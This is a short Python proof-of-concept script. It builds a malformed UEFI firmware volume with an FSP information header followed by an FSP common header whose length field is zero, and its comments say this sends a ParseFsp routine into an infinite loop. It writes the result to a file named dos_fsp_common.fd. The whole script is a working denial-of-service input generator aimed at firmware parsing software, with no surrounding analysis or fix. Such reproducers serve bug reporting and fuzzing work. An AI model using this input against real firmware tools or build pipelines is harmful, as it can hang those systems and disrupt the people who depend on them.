import os
import struct

# Create a malformed FSP binary that triggers an infinite loop in ParseFsp
# FSP_COMMON_HEADER.HeaderLength = 0

def create_malformed_fsp(filename):
    # EFI_FIRMWARE_VOLUME_HEADER
    fv_header = bytearray(b'\x00' * 16) # ZeroVector
    fv_header += b'\x00' * 16 # FileSystemGuid
    fv_header += struct.pack('<Q', 0x1000) # FvLength
    fv_header += b'_FVH' # Signature
    fv_header += struct.pack('<I', 0) # Attributes
    fv_header += struct.pack('<H', 0x48) # HeaderLength
    fv_header += struct.pack('<H', 0) # Checksum
    fv_header += struct.pack('<H', 0) # ExtHeaderOffset
    fv_header += b'\x00' # Reserved
    fv_header += b'\x02' # Revision
    fv_header += b'\x00' * (0x48 - len(fv_header))

    # FFS File Header at offset 0x48
    ffs_header = b'\x00' * 16 # Name
    ffs_header += b'\x00' # IntegrityCheck.Header
    ffs_header += b'\x00' # IntegrityCheck.File
    ffs_header += b'\x19' # Type (EFI_FV_FILETYPE.RAW)
    ffs_header += b'\x00' # Attributes
    ffs_header += struct.pack('<I', 0x200)[0:3] # Size (24-bit)
    ffs_header += b'\x00' # State

    # RAW Section at offset 0x48 + 0x18 = 0x60
    section_header = struct.pack('<I', 0x1E0)[0:3] # Size (24-bit)
    section_header += b'\x19' # Type (EFI_SECTION_TYPE.RAW)

    # FSP_INFORMATION_HEADER at offset 0x60 + 0x04 = 0x64
    fih = b'FSPH' # Signature
    fih += struct.pack('<I', 0x4C) # HeaderLength
    fih += struct.pack('<H', 0) # Reserved1
    fih += b'\x20' # SpecVersion
    fih += b'\x03' # HeaderRevision
    fih += struct.pack('<I', 0) # ImageRevision
    fih += b'TESTFSP ' # ImageId
    fih += struct.pack('<I', 0x1000) # ImageSize
    fih += struct.pack('<I', 0) # ImageBase
    fih += struct.pack('<H', 0) # ImageAttribute
    fih += struct.pack('<H', 0x2000) # ComponentAttribute (FSP-M)
    fih += struct.pack('<I', 0) # CfgRegionOffset
    fih += struct.pack('<I', 0) # CfgRegionSize
    fih += struct.pack('<I', 0) # Reserved2
    fih += struct.pack('<I', 0) # TempRamInitEntryOffset
    fih += struct.pack('<I', 0) # Reserved3
    fih += struct.pack('<I', 0) # NotifyPhaseEntryOffset
    fih += struct.pack('<I', 0) # FspMemoryInitEntryOffset
    fih += struct.pack('<I', 0) # TempRamExitEntryOffset
    fih += struct.pack('<I', 0) # FspSiliconInitEntryOffset
    fih += struct.pack('<I', 0) # FspMultiPhaseSiInitEntryOffset
    fih += struct.pack('<H', 0) # ExtendedImageRevision
    fih += struct.pack('<H', 0) # Reserved4
    fih += struct.pack('<I', 0) # FspMultiPhaseMemInitEntryOffset
    fih += struct.pack('<I', 0) # FspSmmInitEntryOffset

    # FSP_COMMON_HEADER with HeaderLength = 0 at offset 0x64 + 0x4C = 0xB0
    # This will trigger the infinite loop in ParseFsp
    fch = b'XXXX' # Signature (not FSPP)
    fch += struct.pack('<I', 0) # HeaderLength = 0

    fv_data = fv_header + ffs_header + section_header + fih + fch
    fv_data += b'\x00' * (0x1000 - len(fv_data))

    with open(filename, 'wb') as f:
        f.write(fv_data)

if __name__ == '__main__':
    create_malformed_fsp('dos_fsp_common.fd')
    print("Created dos_fsp_common.fd")
